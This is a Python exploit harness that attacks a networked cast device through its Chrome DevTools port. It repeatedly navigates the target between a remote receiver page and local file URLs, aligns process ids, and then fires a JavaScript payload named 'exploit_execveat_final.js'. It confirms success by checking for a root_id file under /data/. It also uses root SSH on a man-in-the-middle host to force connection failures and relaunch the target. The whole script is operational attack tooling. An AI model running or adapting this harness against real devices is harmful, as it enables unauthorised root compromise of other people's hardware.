#!/usr/bin/env python3
"""Nav-only fine alignment loop (small dgap steps). Fire on gap==0."""
import subprocess, re, json, time, sys
IP='192.168.9.96'
FINAL='/tmp/exploit_execveat_final.js'
RECV='https://cast.001060.xyz/receiver.html'
def run(cmd,t=40):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs(n=5):
    for _ in range(n):
        out=run("timeout 12 node /tmp/getprocessinfo.mjs",13)
        try:
            j=json.loads(out.strip().splitlines()[-1])
            if j: return j
        except Exception: pass
        time.sleep(0.2)
    return None
def innerP(n=14):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))>>16
        time.sleep(0.15)
    return None
def nav(u): return run("timeout 20 node /tmp/lstmp.mjs '%s' >/dev/null 2>&1"%u,21)
def recover():
    print('  [recover]',flush=True)
    run('ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 \'L=/home/tkiethuynh/mitm/mitm.log; n0=$(grep -c FAIL_CONN $L); touch /home/tkiethuynh/mitm/fail_conn; for i in $(seq 1 20); do sleep 2; n=$(grep -c FAIL_CONN $L); [ $((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn\' >/dev/null 2>&1',80)
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(20):
        time.sleep(0.6)
        if cdp_ok(): return True
    return False
def proof():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///data/' 1300 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if n=='root_id']
    except Exception: return None
def fire():
    return run('timeout 25 node /tmp/cdp_eval.mjs "$(cat %s)"'%FINAL,26).strip()[-220:]
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 2400
    end=time.time()+budget
    if not cdp_ok() and not recover(): print('no cdp'); sys.exit(1)
    nav(RECV)
    cyc=0; best=9999; hist=[]
    while time.time()<end:
        if not cdp_ok():
            if not recover(): print('lost'); sys.exit(1)
            nav(RECV)
        b=procs()
        if not b: cyc+=1; time.sleep(0.5); continue
        ids={x['id'] for x in b if x['type']=='renderer'}
        cyc+=1
        nav('file:///tmp/')
        P=innerP()
        s=procs()
        if not s or P is None:
            print('c%d fail'%cyc,flush=True); nav(RECV); continue
        new=[x['id'] for x in s if x['type']=='renderer' and x['id'] not in ids]
        if not new:
            nav(RECV); continue
        G=max(new)
        gap=(P-G)%4096
        if gap<best: best=gap
        hist.append(gap)
        if gap<=40 or cyc%10==0:
            print('c%d P=%d G=%d gap=%d best=%d'%(cyc,P,G,gap,best),flush=True)
        if gap==0:
            print('*** ALIGNED -> FIRE ***',flush=True)
            out=fire(); print('fire:',out,flush=True)
            time.sleep(6)
            p=proof(); print('proof /data/root_id:',p,flush=True)
            json.dump({'P':P,'G':G,'fire':out,'proof':p},open('/tmp/hit.json','w'))
            sys.exit(0 if p else 3)
        nav(RECV)
    json.dump(hist,open('/tmp/gaphist.json','w'))
    print('budget done cyc=%d best=%d'%(cyc,best))
